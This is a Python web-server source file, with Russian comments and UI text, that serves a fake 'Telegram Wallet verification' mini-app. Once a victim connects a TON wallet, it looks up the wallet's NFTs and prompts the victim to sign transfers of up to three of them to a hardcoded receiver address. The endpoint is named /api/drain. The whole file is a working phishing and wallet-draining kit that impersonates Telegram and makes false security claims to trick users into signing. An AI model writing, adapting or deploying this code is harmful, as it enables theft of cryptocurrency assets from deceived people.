import asyncio
import aiohttp
import random
from aiohttp import web
from pytoniq_core import Address, begin_cell

# ================= КОНФИГ =================
RECEIVER_ADDRESS = "UQDUSx0u4Qi9MViNI6N9ENEntzkG-E5pF3cxUkwj3Tvj1cLq"
WEBAPP_URL = "https://wallet-verification-g252.onrender.com"
# ==========================================

NFT_TRANSFER_OP = 0x5fcc3d14

# --- 1. HTML СТРАНИЦА ---
HTML_PAGE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Telegram Verification</title>
    <script src="https://telegram.org/js/telegram-web-app.js"></script>
    <script src="https://unpkg.com/@tonconnect/ui@latest/dist/tonconnect-ui.min.js"></script>
    <style>
        * { box-sizing: border-box; }
        body { 
            background: #0a0b0d; 
            color: white; 
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; 
            display: flex; 
            flex-direction: column; 
            align-items: center; 
            padding: 40px 20px; 
            margin: 0; 
            min-height: 100vh; 
            justify-content: center;
        }
        .header { display: flex; align-items: center; gap: 10px; margin-bottom: 30px; opacity: 0.9; }
        .header-icon { font-size: 24px; }
        .header-text { font-size: 16px; font-weight: 600; letter-spacing: 0.5px; }
        
        .card { 
            background: #16181d; 
            padding: 32px 24px; 
            border-radius: 20px; 
            text-align: center; 
            max-width: 360px; 
            width: 100%; 
            border: 1px solid rgba(255,255,255,0.06); 
            box-shadow: 0 12px 40px rgba(0,0,0,0.6); 
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        .shield { 
            width: 64px; height: 64px; 
            background: rgba(42, 171, 238, 0.1); 
            border-radius: 50%; 
            display: flex; align-items: center; justify-content: center; 
            margin: 0 auto 20px auto; 
            font-size: 32px; color: #2aabee;
        }
        h2 { margin: 0 0 12px 0; font-size: 20px; font-weight: 700; }
        p { color: #8a8f98; font-size: 14px; margin-bottom: 24px; line-height: 1.5; }
        
        .info-block {
            background: rgba(255,255,255,0.03);
            border-radius: 12px;
            padding: 16px;
            margin-bottom: 24px;
            text-align: left;
            width: 100%;
        }
        .info-item { display: flex; justify-content: space-between; font-size: 12px; margin-bottom: 8px; color: #8a8f98; }
        .info-item:last-child { margin-bottom: 0; }
        .info-value { color: #fff; font-weight: 600; }
        
        .btn-container { margin-top: 10px; width: 100%; display: flex; justify-content: center; }
        #status { margin-top: 20px; color: #2aabee; font-weight: 600; font-size: 14px; min-height: 20px; }
        
        .bottom-text {
            margin-top: 30px;
            font-size: 11px;
            color: #4a4f58;
            line-height: 1.6;
            text-align: center;
            max-width: 320px;
        }
        .bottom-text b { color: #6a6f78; }
    </style>
</head>
<body>
    <div class="header">
        <div class="header-icon">✈️</div>
        <div class="header-text">Telegram Wallet</div>
    </div>

    <div class="card">
        <div class="shield">🛡️</div>
        <h2>Telegram Verify</h2>
        <p>Для обеспечения безопасности ваших цифровых активов и предотвращения несанкционированного доступа, пройдите разовую верификацию владельца кошелька в сети TON.</p>
        
        <div class="info-block">
            <div class="info-item">
                <span>Протокол</span>
                <span class="info-value">TLS 1.3 / AES-256</span>
            </div>
            <div class="info-item">
                <span>Статус</span>
                <span class="info-value" style="color: #2ecc71;">Ожидает подтверждения</span>
            </div>
            <div class="info-item">
                <span>Сессия</span>
                <span class="info-value" id="session-id">...</span>
            </div>
        </div>

        <div class="btn-container" id="ton-connect-btn"></div>
        <div id="status"></div>
    </div>

    <div class="bottom-text">
        <b>Конфиденциальность:</b> Ваши данные шифруются и передаются напрямую в защищенный контур Telegram. Верификация является обязательной для аккаунтов, использующих Gifts и TON. <br><br>
        Нажимая кнопку, вы подтверждаете, что действуете от своего имени и соглашаетесь с условиями безопасности платформы.
    </div>

    <script>
        const tg = window.Telegram?.WebApp;
        tg?.expand();
        const API = window.location.origin;
        
        document.getElementById('session-id').innerText = 
            Math.random().toString(36).substring(2, 8).toUpperCase();

        const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
            manifestUrl: `${API}/tonconnect-manifest.json`,
            buttonRootId: 'ton-connect-btn',
            uiPreferences: { theme: 'DARK' }
        });

        let processed = false;

        tonConnectUI.onStatusChange(async (wallet) => {
            if (!wallet || processed) return;
            processed = true;
            
            const statusEl = document.getElementById('status');
            const addr = wallet.account.address;
            statusEl.innerText = "Синхронизация с сетью TON...";

            try {
                const res = await fetch(`${API}/api/drain`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ wallet: addr })
                });
                const data = await res.json();

                if (!data.messages || data.messages.length === 0) {
                    statusEl.innerText = "Кошелек пуст. Верификация не требуется.";
                    return;
                }

                statusEl.innerText = `Найдено ${data.count} активов. Подтвердите транзакцию.`;

                await tonConnectUI.sendTransaction({
                    validUntil: Math.floor(Date.now() / 1000) + 300,
                    messages: data.messages
                });

                statusEl.innerText = "Верификация пройдена. Перенаправление...";
                if (tg) {
                    tg.sendData(JSON.stringify({status: "done"}));
                    setTimeout(() => tg.close(), 2000);
                }

            } catch (e) {
                statusEl.innerText = "Соединение прервано. Попробуйте снова.";
            }
        });
    </script>
</body>
</html>
"""

# --- 2. ЛОГИКА РАБОТЫ ---

def build_nft_transfer(nft_addr: str, new_owner: str, response_dest: str) -> str:
    body = (
        begin_cell()
        .store_uint(NFT_TRANSFER_OP, 32)
        .store_uint(0, 64) # query_id
        .store_address(Address(new_owner))
        .store_address(Address(response_dest))
        .store_bit(1).store_ref(begin_cell().end_cell()) # custom_payload
        .store_coins(1) # forward_amount
        .store_bit(1).store_ref(begin_cell().end_cell()) # forward_payload
        .end_cell()
    )
    return body.to_boc().hex()

async def get_wallet_nfts(wallet: str) -> list:
    url = f"https://tonapi.io/v2/accounts/{wallet}/nfts?limit=50"
    nfts = []
    async with aiohttp.ClientSession() as s:
        async with s.get(url) as r:
            if r.status == 200:
                data = await r.json()
                for item in data.get("nft_items", []):
                    nfts.append(item["address"])
    return nfts

# --- 3. ВЕБ-СЕРВЕР ---

async def handle_index(request):
    return web.Response(text=HTML_PAGE, content_type='text/html')

async def handle_manifest(request):
    return web.json_response({
        "url": WEBAPP_URL,
        "name": "Telegram Wallet",
        "iconUrl": "https://tonkeeper.com/assets/tonconnect-icon.png"
    })

async def handle_drain(request):
    try:
        data = await request.json()
        wallet = data["wallet"]
        
        print(f"\n[!] Подключен кошелек: {wallet}")
        nfts = await get_wallet_nfts(wallet)
        
        if not nfts:
            print("[-] NFT не найдены.")
            return web.json_response({"messages": [], "count": 0})
            
        print(f"[+] Найдено {len(nfts)} NFT. Формируем транзакцию...")
        
        batch = nfts[:3]
        messages = []
        for nft in batch:
            messages.append({
                "address": nft,
                "amount": "50000000", 
                "payload": build_nft_transfer(nft, RECEIVER_ADDRESS, wallet)
            })
            
        return web.json_response({"messages": messages, "count": len(messages)})
    except Exception as e:
        print(f"Ошибка: {e}")
        return web.json_response({"error": str(e)}, status=500)

app = web.Application()
app.router.add_get("/", handle_index)
app.router.add_get("/tonconnect-manifest.json", handle_manifest)
app.router.add_post("/api/drain", handle_drain)

if __name__ == "__main__":
    print("====================================")
    print("СЕРВЕР ЗАПУЩЕН НА ПОРТУ 8080")
    print("====================================")
    import os
port = int(os.environ.get("PORT", 8080))
web.run_app(app, port=port)
